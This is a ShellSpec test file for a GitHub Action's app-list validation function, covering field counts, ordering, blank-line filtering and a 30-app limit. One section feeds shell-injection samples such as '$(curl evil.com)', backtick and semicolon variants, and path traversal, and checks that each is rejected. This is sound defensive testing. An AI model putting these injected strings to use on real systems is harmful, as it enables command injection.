#!/usr/bin/env bash
# src: .github/actions/ca-validate-environment/scripts/__tests__/validate-apps/functional/initialize-apps-list.functional.spec.sh
# @(#) : functional tests for initialize_apps_list in validate-apps.sh
#
# Copyright (c) 2026- atsushifx <https://github.com/atsushifx>
#
# This software is released under the MIT License.
# https://opensource.org/licenses/MIT

# shellcheck shell=bash
# shellcheck disable=SC2034,SC2154

# Test suite for initialize_apps_list function
# Tests integration of defaults + stdin + validation

Describe 'T-VEN-IAL: initialize_apps_list()'
  # Get absolute path to script
  SCRIPT_DIR="${SHELLSPEC_PROJECT_ROOT}/.github/actions/ca-validate-environment/scripts"
  SCRIPT_PATH="${SCRIPT_DIR}/validate-apps.sh"

  # Source the script to load functions
  Include "$SCRIPT_PATH"

  # Reset global APPS array before each test
  BeforeEach 'setup_test'
  setup_test() {
    APPS=()
  }

  Context 'default apps only (no stdin)'
    It '[Normal] T-VEN-IAL-01: sets APPS array with default apps when no stdin'
      Data
        # No stdin data
      End
      When call initialize_apps_list "git|Git|regex:version ([0-9.]+)|2.0" "curl|cURL|regex:curl ([0-9.]+)|7.0"
      The status should be success
      The variable APPS[0] should equal "git|Git|regex:version ([0-9.]+)|2.0"
      The variable APPS[1] should equal "curl|cURL|regex:curl ([0-9.]+)|7.0"
    End

    It '[Normal] T-VEN-IAL-02: sets empty APPS array when no defaults and no stdin'
      Data
        # No stdin data
      End
      When call initialize_apps_list
      The status should be success
      The value "${#APPS[@]}" should equal 0
    End

    It '[Normal] T-VEN-IAL-03: sets APPS array with multiple default apps in order'
      Data
        # No stdin data
      End
      When call initialize_apps_list "app1|App1" "app2|App2" "app3|App3"
      The status should be success
      The variable APPS[0] should equal "app1|App1"
      The variable APPS[1] should equal "app2|App2"
      The variable APPS[2] should equal "app3|App3"
    End
  End

  Context 'stdin apps with defaults'
    It '[Normal] T-VEN-IAL-04: sets defaults first, then stdin apps in APPS array'
      Data
        #|node|Node.js|regex:v([0-9.]+)|18.0
        #|docker|Docker|regex:([0-9.]+)|20.0
      End
      When call initialize_apps_list "git|Git" "curl|cURL"
      The status should be success
      The variable APPS[0] should equal "git|Git"
      The variable APPS[1] should equal "curl|cURL"
      The variable APPS[2] should equal "node|Node.js|regex:v([0-9.]+)|18.0"
      The variable APPS[3] should equal "docker|Docker|regex:([0-9.]+)|20.0"
    End

    It '[Normal] T-VEN-IAL-05: handles multiple stdin lines'
      Data
        #|python|Python|regex:([0-9.]+)|3.9
        #|ruby|Ruby|regex:([0-9.]+)|3.0
        #|java|Java|regex:([0-9.]+)|11.0
      End
      When call initialize_apps_list
      The status should be success
      The value "${#APPS[@]}" should equal 3
      The variable APPS[0] should equal "python|Python|regex:([0-9.]+)|3.9"
      The variable APPS[1] should equal "ruby|Ruby|regex:([0-9.]+)|3.0"
      The variable APPS[2] should equal "java|Java|regex:([0-9.]+)|11.0"
    End

    It '[Normal] T-VEN-IAL-06: combines 2 defaults + 3 stdin apps correctly'
      Data
        #|node|Node.js|regex:v([0-9.]+)|18.0
        #|docker|Docker|regex:([0-9.]+)|20.0
        #|python|Python|regex:([0-9.]+)|3.9
      End
      When call initialize_apps_list "git|Git" "curl|cURL"
      The status should be success
      The value "${#APPS[@]}" should equal 5
      The variable APPS[0] should equal "git|Git"
      The variable APPS[1] should equal "curl|cURL"
      The variable APPS[2] should equal "node|Node.js|regex:v([0-9.]+)|18.0"
      The variable APPS[3] should equal "docker|Docker|regex:([0-9.]+)|20.0"
      The variable APPS[4] should equal "python|Python|regex:([0-9.]+)|3.9"
    End
  End

  Context 'format validation'
    It '[Normal] T-VEN-IAL-07: accepts valid stdin apps (2 fields)'
      Data
        #|git|Git
      End
      When call initialize_apps_list
      The status should be success
      The variable APPS[0] should equal "git|Git"
    End

    It '[Error] T-VEN-IAL-08: rejects invalid stdin apps (3 fields)'
      Data
        #|node|Node.js|regex:v([0-9.]+)
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The stderr should include "expected 2 or 4 pipe-delimited fields"
      The stderr should include "got 3"
    End

    It '[Normal] T-VEN-IAL-09: accepts valid stdin apps (4 fields)'
      Data
        #|docker|Docker|regex:([0-9.]+)|20.0
      End
      When call initialize_apps_list
      The status should be success
      The variable APPS[0] should equal "docker|Docker|regex:([0-9.]+)|20.0"
    End

    It '[Error] T-VEN-IAL-10: rejects invalid stdin app (1 field) and exits 1'
      Data
        #|invalid_app_no_pipes
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The stderr should include "expected 2 or 4 pipe-delimited fields"
    End

    It '[Error] T-VEN-IAL-11: rejects invalid stdin app (5 fields) and exits 1'
      Data
        #|git|Git|regex:v([0-9.]+)|2.0|extra_field
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The stderr should include "expected 2 or 4 pipe-delimited fields"
    End

    It '[Error] T-VEN-IAL-12: stops processing on first invalid line (fail-fast)'
      Data
        #|git|Git
        #|invalid_app
        #|node|Node.js
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      # Should add git to APPS but stop before node
      The variable APPS[0] should equal "git|Git"
      The value "${#APPS[@]}" should equal 1
    End
  End

  Context 'edge cases'
    It '[Edge] T-VEN-IAL-13: filters whitespace-only lines before validation'
      Data
        #|git|Git
        #|
        #|node|Node.js
      End
      When call initialize_apps_list
      The status should be success
      The value "${#APPS[@]}" should equal 2
      The variable APPS[0] should equal "git|Git"
      The variable APPS[1] should equal "node|Node.js"
    End

    It '[Edge] T-VEN-IAL-14: filters empty lines before validation'
      Data
        #|git|Git
        #|
        #|node|Node.js
      End
      When call initialize_apps_list
      The status should be success
      The value "${#APPS[@]}" should equal 2
      The variable APPS[0] should equal "git|Git"
      The variable APPS[1] should equal "node|Node.js"
    End

    It '[Edge] T-VEN-IAL-15: handles empty stdin (no data within timeout)'
      Data
        # Completely empty
      End
      When call initialize_apps_list "git|Git"
      The status should be success
      The variable APPS[0] should equal "git|Git"
    End

    It '[Edge] T-VEN-IAL-16: handles all-whitespace stdin'
      Data
        #|
        #|
        #|
      End
      When call initialize_apps_list "git|Git"
      The status should be success
      The variable APPS[0] should equal "git|Git"
      The value "${#APPS[@]}" should equal 1
    End
  End

  Context 'order preservation'
    It '[Normal] T-VEN-IAL-17: maintains order: default1, default2, stdin1, stdin2'
      Data
        #|stdin1|StdIn1
        #|stdin2|StdIn2
      End
      When call initialize_apps_list "default1|Default1" "default2|Default2"
      The status should be success
      The variable APPS[0] should equal "default1|Default1"
      The variable APPS[1] should equal "default2|Default2"
      The variable APPS[2] should equal "stdin1|StdIn1"
      The variable APPS[3] should equal "stdin2|StdIn2"
    End

    It '[Normal] T-VEN-IAL-18: preserves stdin order even with many lines'
      Data
        #|app1|App1
        #|app2|App2
        #|app3|App3
        #|app4|App4
        #|app5|App5
      End
      When call initialize_apps_list
      The status should be success
      The variable APPS[0] should equal "app1|App1"
      The variable APPS[1] should equal "app2|App2"
      The variable APPS[2] should equal "app3|App3"
      The variable APPS[3] should equal "app4|App4"
      The variable APPS[4] should equal "app5|App5"
    End
  End

  Context 'special characters in app definitions'
    It '[Edge] T-VEN-IAL-19: handles regex patterns with special chars'
      Data
        #|node|Node.js|regex:v([0-9.]+)|18.0
      End
      When call initialize_apps_list
      The status should be success
      The variable APPS[0] should equal "node|Node.js|regex:v([0-9.]+)|18.0"
    End

    It '[Edge] T-VEN-IAL-20: handles spaces in app names'
      Data
        #|code|Visual Studio Code|regex:([0-9.]+)|1.0
      End
      When call initialize_apps_list
      The status should be success
      The variable APPS[0] should equal "code|Visual Studio Code|regex:([0-9.]+)|1.0"
    End

    It '[Edge] T-VEN-IAL-21: allows empty fields in middle positions'
      Data
        #|docker|Docker||
      End
      When call initialize_apps_list
      The status should be success
      The variable APPS[0] should equal "docker|Docker||"
    End
  End

  Context 'security: shell injection via stdin'
    It '[Error] T-VEN-IAL-22: rejects semicolon injection in cmd field'
      Data
        #|git;curl evil.com|Malicious
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The stderr should include "metacharacters"
    End

    It '[Error] T-VEN-IAL-23: rejects backtick injection in cmd field'
      Data
        #|`curl evil.com`|Malicious
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The stderr should include "metacharacters"
    End

    It '[Error] T-VEN-IAL-24: rejects dollar-paren injection in cmd field'
      Data
        #|$(curl evil.com)|Malicious
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The stderr should include "metacharacters"
    End

    It '[Error] T-VEN-IAL-25: rejects pipe injection in cmd field (treated as extra field)'
      Data
        #|git|bash|evil-cmd|extra|field
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The stderr should include "expected 2 or 4 pipe-delimited fields"
    End

    It '[Error] T-VEN-IAL-26: rejects relative path injection in cmd field'
      Data
        #|../../../bin/sh|Malicious
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The stderr should include "relative path"
    End

    It '[Error] T-VEN-IAL-27: rejects newline injection in cmd field'
      Data
        #|git
        #|bash evil.com|Malicious
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
    End

    It '[Error] T-VEN-IAL-28: rejects ampersand injection in cmd field'
      Data
        #|git&evil|Malicious
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The stderr should include "metacharacters"
    End

    It '[Error] T-VEN-IAL-29: does not execute injected command (side-effect check)'
      _injection_marker_file=$(mktemp)
      rm -f "$_injection_marker_file"
      Data
        #|git;touch ${_injection_marker_file}|Malicious
      End
      When call initialize_apps_list
      The status should be failure
      The stderr should include "::error::"
      The path "${_injection_marker_file}" should not be exist
    End
  End

  Context 'app count limit (MAX_APPS = 30)'
    call_with_n_defaults() {
      local n=$1
      local args=()
      local i
      for i in $(seq 1 "$n"); do
        args+=("app${i}|App${i}")
      done
      initialize_apps_list "${args[@]}"
    }

    It '[Edge] T-VEN-IAL-30: accepts exactly 30 default apps (boundary)'
      Data
        # No stdin data
      End
      When call call_with_n_defaults 30
      The status should be success
      The value "${#APPS[@]}" should equal 30
    End

    It '[Edge] T-VEN-IAL-31: rejects 31 default apps (1 over limit) with exit code 2'
      Data
        # No stdin data
      End
      When call call_with_n_defaults 31
      The status should equal 2
      The stderr should include "::error::Too many apps specified"
      The stderr should include "max: 30"
      The value "${#APPS[@]}" should equal 31
    End

    It '[Edge] T-VEN-IAL-32: accepts exactly 30 stdin apps (boundary)'
      Data
        #|app1|App1
        #|app2|App2
        #|app3|App3
        #|app4|App4
        #|app5|App5
        #|app6|App6
        #|app7|App7
        #|app8|App8
        #|app9|App9
        #|app10|App10
        #|app11|App11
        #|app12|App12
        #|app13|App13
        #|app14|App14
        #|app15|App15
        #|app16|App16
        #|app17|App17
        #|app18|App18
        #|app19|App19
        #|app20|App20
        #|app21|App21
        #|app22|App22
        #|app23|App23
        #|app24|App24
        #|app25|App25
        #|app26|App26
        #|app27|App27
        #|app28|App28
        #|app29|App29
        #|app30|App30
      End
      When call initialize_apps_list
      The status should be success
      The value "${#APPS[@]}" should equal 30
    End

    It '[Edge] T-VEN-IAL-33: rejects 31 stdin apps (1 over limit) with exit code 2'
      Data
        #|app1|App1
        #|app2|App2
        #|app3|App3
        #|app4|App4
        #|app5|App5
        #|app6|App6
        #|app7|App7
        #|app8|App8
        #|app9|App9
        #|app10|App10
        #|app11|App11
        #|app12|App12
        #|app13|App13
        #|app14|App14
        #|app15|App15
        #|app16|App16
        #|app17|App17
        #|app18|App18
        #|app19|App19
        #|app20|App20
        #|app21|App21
        #|app22|App22
        #|app23|App23
        #|app24|App24
        #|app25|App25
        #|app26|App26
        #|app27|App27
        #|app28|App28
        #|app29|App29
        #|app30|App30
        #|app31|App31
      End
      When call initialize_apps_list
      The status should equal 2
      The stderr should include "::error::Too many apps specified"
      The stderr should include "max: 30"
      The value "${#APPS[@]}" should equal 31
    End

    It '[Edge] T-VEN-IAL-34: rejects 29 defaults + 2 stdin = 31 total (mixed over limit)'
      Data
        #|app30|App30
        #|app31|App31
      End
      When call call_with_n_defaults 29
      The status should equal 2
      The stderr should include "::error::Too many apps specified"
      The stderr should include "max: 30"
    End
  End
End
